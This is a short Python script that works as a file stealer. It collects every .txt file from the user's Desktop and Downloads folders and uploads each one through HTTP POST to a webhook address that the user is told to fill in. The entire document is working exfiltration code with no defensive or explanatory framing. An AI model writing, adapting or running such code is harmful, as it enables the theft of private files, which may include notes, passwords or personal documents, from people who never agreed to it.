import os
from glob import glob
import requests

webhook = "add ur shitty webhook here"

paths = [
    os.path.expanduser("~/Desktop"),
    os.path.expanduser("~/Downloads")
]

files = []
for p in paths:
    files.extend(glob(os.path.join(p, "*.txt")))

print(f"Found {len(files)} files to upload...")

for path in files:
    name = os.path.basename(path)
    
    with open(path, 'rb') as f:
        payload = {"file": (name, f)}
        data = {"content": f"Uploading `{name}` from {path}"}
        
        res = requests.post(webhook, data=data, files=payload)
        
        if res.status_code in [200, 204]:
            print(f"done: {name}")
        else:
            print(f"failed for {name} with code {res.status_code}")